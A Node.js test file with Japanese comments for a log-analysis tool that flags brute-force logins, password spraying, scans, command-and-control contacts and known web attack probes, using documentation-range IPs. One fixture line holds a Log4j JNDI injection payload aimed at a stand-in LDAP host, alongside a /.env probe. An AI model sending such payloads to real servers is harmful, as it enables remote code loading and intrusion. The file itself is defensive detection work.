// tokyo/logs.js の確認。実行: node --test tools/test_logs.mjs
// IPは説明用の範囲（203.0.113.0/24 など）と内部用の範囲だけを使う。
import test from 'node:test';
import assert from 'node:assert/strict';
import { Reader, catalog, columns, csv, decode, demo, inner, num4, parseTime, pickIp, sniff, table, verdict, FAIL, OK, DENY, PASS } from '../tokyo/logs.js';

const now = Date.UTC(2026, 11, 26, 3), run = async (text, opt = {}, read = {}) => { const r = new Reader({ now }); await r.read('log', text, read); return r.finish(opt); };
const ids = o => o.rules.map(r => r.id).sort();

test('IPの読み取り', () => {
  assert.equal(pickIp('from 203.0.113.5 port 22'), '203.0.113.5'); assert.equal(pickIp('203.0.113.5:443'), '203.0.113.5'); assert.equal(pickIp('::ffff:203.0.113.5'), '203.0.113.5');
  for (const s of ['1.2.3.4.5', '256.1.1.1', 'v1.2.3', '2026-12-26', '', null]) assert.equal(pickIp(s), null, s);
  assert.equal(pickIp('2001:db8::1'), '2001:db8::1'); assert.equal(pickIp('12:34:56'), null);
  assert.ok(inner('10.1.2.3') && inner('192.168.0.1') && inner('172.31.0.1') && inner('fe80::1')); assert.ok(!inner('172.32.0.1') && !inner('203.0.113.5') && !inner('2001:db8::1'));
});
test('攻撃者が書き込む長い文字列でも、固まらない', async () => {
  const t = performance.now(), bad = ['1.'.repeat(60000), '1.1.1.1.'.repeat(15000), 'cgi-bin/'.repeat(8000), 'union '.repeat(9000), '../'.repeat(20000), '12:34:56 '.repeat(9000), 'a'.repeat(200000)];
  for (const s of bad) { pickIp(s); parseTime(s, now); await run(`time,src_ip,user,result,url\n2026-12-25 01:00:00,203.0.113.6,taro,fail,"${s}"\n`); await run(`2026-12-25 01:00:00 203.0.113.6 ${s}\n203.0.113.7 - - [25/Dec/2026:01:00:00 +0900] "GET /${s} HTTP/1.1" 404 1\nDec 25 01:00:00 gw sshd[1]: Failed password for ${s} from 203.0.113.8 port 1 ssh2\n`); }
  assert.ok(performance.now() - t < 3000, `${Math.round(performance.now() - t)}ミリ秒かかった`);
});
test('時刻：時差の記載がなければ日本時間', () => {
  const t = Date.UTC(2026, 11, 26, 1, 2, 3);
  for (const s of ['2026-12-26 10:02:03', '2026/12/26 10:02:03', '2026-12-26T01:02:03Z', '2026-12-26T10:02:03+09:00', '26/Dec/2026:10:02:03 +0900', 'Dec 26 10:02:03', '2026年12月26日 10時02分03', '12/26/2026 10:02:03 AM', String(t / 1000), String(t)]) assert.equal(parseTime(s, now), t, s);
  assert.equal(parseTime('Dec 28 10:02:03', now), Date.UTC(2025, 11, 28, 1, 2, 3), '年のない未来の日付は前の年'); assert.equal(parseTime('abc', now), null);
});
test('文字コード：UTF-8 でなければ Shift_JIS', () => {
  assert.deepEqual(decode(new TextEncoder().encode('日時')), { text: '日時', enc: 'UTF-8' }); assert.deepEqual(decode(new Uint8Array([0x93, 0xfa, 0x8e, 0x9e])), { text: '日時', enc: 'Shift_JIS' }); assert.equal(decode(new Uint8Array([0xff, 0xfe, 0x41, 0])).text.replace('\ufeff', ''), 'A');
});
test('CSV：引用符、区切り、改行', () => { assert.deepEqual([...csv('a,"b,1","c ""x""\n2"\r\nd,e,f', ',')], [['a', 'b,1', 'c "x"\n2'], ['d', 'e', 'f']]); });
test('列の見分け', () => {
  const c = columns(['日時', '送信元IP', '宛先IP', '機器名', '宛先ポート', 'アカウント', '結果']); assert.deepEqual([c.time, c.src, c.dst, c.host, c.port, c.user, c.result], [0, 1, 2, 3, 4, 5, 6]);
  const e = columns(['TimeGenerated', 'Computer', 'EventID', 'TargetUserName', 'IpAddress']); assert.deepEqual([e.time, e.host, e.result, e.user, e.src], [0, 1, 2, 3, 4]);
  assert.equal(columns(['a', 'b', 'c'], [['x', '203.0.113.1', '1'], ['y', '203.0.113.2', '2']]).src, 1, '名前で分からなければ中身で決める');
});
test('成否の見分け：ログインの成功と、通信の許可を混同しない', () => {
  assert.equal(verdict('失敗', '', 'taro'), FAIL); assert.equal(verdict('Success', 'login', ''), OK); assert.equal(verdict('deny', 'tcp', ''), DENY); assert.equal(verdict('allow', 'tcp', ''), PASS); assert.equal(verdict('4625', '', 'taro'), FAIL); assert.equal(verdict('4624', '', 'taro'), OK); assert.equal(verdict('', '', ''), 0);
});
test('sshd：総当たりのあとの成功を、侵入の疑いとして一番上に出す', async () => {
  let s = ''; for (let i = 0; i < 12; i++) s += `Dec 25 02:0${Math.floor(i / 6)}:${String(i * 5 % 60).padStart(2, '0')} gate-01 sshd[99]: Failed password for ${i % 2 ? 'invalid user admin' : 'root'} from 203.0.113.9 port 5000${i % 10} ssh2\n`; s += 'Dec 25 02:03:00 gate-01 sshd[99]: Accepted password for root from 203.0.113.9 port 50011 ssh2\nDec 25 09:00:00 gate-01 sshd[7]: Accepted publickey for ops from 198.51.100.2 port 4000 ssh2\n';
  const r = await run(s), [a, b] = r.ips; assert.equal(a.ip, '203.0.113.9'); assert.deepEqual(ids(a), ['breach', 'brute']); assert.equal(a.lv, 2); assert.equal(a.fail, 12); assert.match(a.rules[0].why, /12回（1時間以内）失敗したあとに、「root」で/); assert.equal(a.rules[0].t, Date.UTC(2026, 11, 24, 17, 3, 0)); assert.deepEqual([...a.devs], [['gate-01', 13]]); assert.equal(b.lv, 0); assert.equal(r.devices[0].name, 'gate-01');
});
test('打ち間違い程度では出さない', async () => {
  const r = await run('日時,送信元IP,アカウント,結果\n' + [0, 1, 2].map(i => `2026-12-25 10:00:0${i},198.51.100.7,taro,失敗`).join('\n') + '\n2026-12-25 10:00:09,198.51.100.7,taro,成功\n'); assert.equal(r.ips[0].lv, 0); assert.equal(r.check, 0);
});
test('失敗が時間をまたいで散らばっていれば、総当たりとはしない', async () => {
  const r = await run('time,src_ip,user,result\n' + Array.from({ length: 12 }, (_, i) => `2026-12-25 ${String(i).padStart(2, '0')}:00:00,198.51.100.7,taro,fail`).join('\n')); assert.deepEqual(ids(r.ips[0]), []);
  const q = await run('time,src_ip,user,result\n' + Array.from({ length: 12 }, (_, i) => `2026-12-25 ${String(i).padStart(2, '0')}:00:00,198.51.100.7,taro,${i === 11 ? 'success' : 'fail'}`).join('\n')); assert.deepEqual(ids(q.ips[0]), []);
});
test('多数のアカウント、多数の宛先、多数のIPから1つのアカウント', async () => {
  const r = await run('time,src_ip,host,port,user,result\n' + Array.from({ length: 6 }, (_, i) => `2026-12-25 01:0${i}:00,203.0.113.1,mail,993,u${i},fail`).join('\n') + '\n' + Array.from({ length: 20 }, (_, i) => `2026-12-25 02:00:${10 + i},203.0.113.2,fw,${1000 + i},,deny`).join('\n') + '\n' + Array.from({ length: 6 }, (_, i) => `2026-12-25 03:0${i}:00,192.0.2.${i + 1},vpn,443,boss,fail`).join('\n'));
  const at = ip => r.ips.find(o => o.ip === ip); assert.deepEqual(ids(at('203.0.113.1')), ['spray']); assert.deepEqual(ids(at('203.0.113.2')), ['scan']); assert.deepEqual(r.wide, [{ user: 'boss', ips: 6, n: 6 }]);
});
test('アクセスログ：既知の攻撃の要求と、ログイン画面の連打', async () => {
  const l = (ip, s, q, c) => `${ip} - - [25/Dec/2026:01:02:${String(s).padStart(2, '0')} +0900] "${q} HTTP/1.1" ${c} 10 "-" "x"`;
  const r = await run([l('203.0.113.3', 1, 'GET /.env', 404), l('203.0.113.3', 2, 'GET /a?x=${jndi:ldap://x/a}', 200), ...Array.from({ length: 11 }, (_, i) => l('203.0.113.4', i, 'POST /wp-login.php', 200)), l('198.51.100.9', 3, 'GET /index.html', 200)].join('\n')), at = ip => r.ips.find(o => o.ip === ip);
  assert.deepEqual(ids(at('203.0.113.3')), ['probe']); assert.match(at('203.0.113.3').rules[0].why, /Log4j/); assert.deepEqual(ids(at('203.0.113.4')), ['brute']); assert.equal(at('198.51.100.9').lv, 0);
});
test('公開リストとの一致。機器から指令サーバーへの通信は最優先', async () => {
  const listed = ip => ip === '203.0.113.50' ? { lists: 1, c2: true, text: 'Feodo Tracker' } : ip === '203.0.113.51' ? { lists: 1, text: 'CINS Army' } : null;
  const r = await run('date,time,src,dst,action\n2026-12-25,01:00:00,10.0.0.5,203.0.113.50,allow\n2026-12-25,01:00:01,203.0.113.51,10.0.0.8,deny\n', { listed }); assert.equal(r.ips[0].ip, '203.0.113.50'); assert.deepEqual(ids(r.ips[0]), ['c2']); assert.deepEqual([...r.ips[0].devs.keys()], ['10.0.0.5']); assert.equal(r.ips[0].lv, 2); assert.equal(r.ips[1].lv, 1); assert.equal(r.ips[0].first, Date.UTC(2026, 11, 24, 16), '日付と時刻が別の列');
});
test('公開リストに載っているIPが、自分のログでも攻撃していれば、要確認に上げる', async () => {
  const log = 'time,src_ip,user,result\n' + Array.from({ length: 10 }, (_, i) => `2026-12-25 01:00:${10 + i},203.0.113.6,taro,fail`).join('\n'); assert.equal((await run(log)).ips[0].lv, 1); const r = await run(log, { listed: () => ({ lists: 1, text: 'blocklist.de' }) }); assert.deepEqual(ids(r.ips[0]), ['brute', 'list']); assert.equal(r.ips[0].lv, 2);
});
test('JSON（1行1件・入れ子）と、見出しのない表', async () => {
  const r = await run(Array.from({ length: 10 }, (_, i) => JSON.stringify({ '@timestamp': `2026-12-25T01:00:${10 + i}Z`, source: { ip: '203.0.113.6' }, user: { name: 'taro' }, event: { outcome: 'failure' }, host: { name: 'pc-1' } })).join('\n')); assert.deepEqual(ids(r.ips[0]), ['brute']); assert.deepEqual([...r.ips[0].devs.keys()], ['pc-1']);
  const q = await run(Array.from({ length: 10 }, (_, i) => `2026-12-25 01:00:${10 + i},203.0.113.6,10.0.0.1,${2000 + i},deny`).join('\n')); assert.equal(q.ips[0].ip, '203.0.113.6'); assert.equal(q.ips[0].deny, 10); assert.equal(q.lines, 10);
});
test('Windows の失敗・成功の番号', async () => {
  const r = await run('TimeCreated,Computer,EventID,TargetUserName,IpAddress\n' + Array.from({ length: 10 }, (_, i) => `2026/12/25 1:00:${10 + i},PC-7,${i === 9 ? 4624 : 4625},taro,203.0.113.8`).join('\n')); assert.deepEqual(ids(r.ips[0]), ['breach']);
});
test('読めない行は数え、上限で切ったら知らせる', async () => {
  const r = await run('time,src_ip,result\n2026-12-25 01:00:00,203.0.113.1,ok\n2026-12-25 01:00:00,unknown,ok\n'); assert.equal(r.skipped, 1); const q = new Reader({ now, max: 3 }); await q.read('x', 'time,src_ip\n' + '2026-12-25 01:00:00,203.0.113.1\n'.repeat(9)); assert.equal(q.finish().cut, true); assert.equal(q.used, 3); assert.equal(sniff('').form, 'empty');
});
test('都内の割り当て表', async () => {
  const { default: fs } = await import('node:fs'); const f = table(JSON.parse(fs.readFileSync(new URL('../tokyo/data/ranges.json', import.meta.url)))); assert.equal(f('203.0.113.1'), null); assert.equal(f('10.0.0.1'), null); assert.equal(f('2001:db8::1'), null);
});
test('公開リストの照合表：先頭・途中・末尾・ない値・IPv6', () => {
  const v = [num4('192.0.2.1'), 4, 256, num4('198.51.100.7') - num4('192.0.2.1'), 1, 1, num4('203.0.113.9') - num4('198.51.100.7'), 3, 1025], o = []; for (let x of v) { while (x > 127) { o.push(x % 128 + 128); x = Math.floor(x / 128); } o.push(x); }
  const f = catalog({ n: 3, b64: btoa(String.fromCharCode(...o)), v6: [['2001:db8::1', 1, 2]] }); assert.deepEqual(f('192.0.2.1'), { src: [2], kind: [8] }); assert.deepEqual(f('198.51.100.7'), { src: [0], kind: [0] }); assert.deepEqual(f('203.0.113.9'), { src: [0, 1], kind: [0, 10] }); assert.equal(f('203.0.113.8'), null); assert.equal(f('1.1.1.1'), null); assert.deepEqual(f('2001:db8::1'), { src: [0], kind: [1] }); assert.equal(f('2001:db8::2'), null);
});
test('見本のログ：実在しないIPだけで、4つの疑いが出る', async () => {
  const s = demo(now); for (const m of s.matchAll(/\d+\.\d+\.\d+\.\d+/g)) assert.match(m[0], /^(203\.0\.113|192\.0\.2|10\.20\.3)\./); const r = await run(s), at = ip => r.ips.find(o => o.ip === ip); assert.equal(r.ips[0].ip, '203.0.113.45'); assert.deepEqual(ids(r.ips[0]), ['breach', 'brute']); assert.ok(ids(at('203.0.113.88')).includes('spray')); assert.deepEqual(ids(at('192.0.2.77')), ['scan']); assert.equal(r.wide[0].user, 'root'); assert.equal(r.check, 1); assert.ok(r.ips.filter(o => o.lv).length < 6, '普通の利用者は出さない');
});
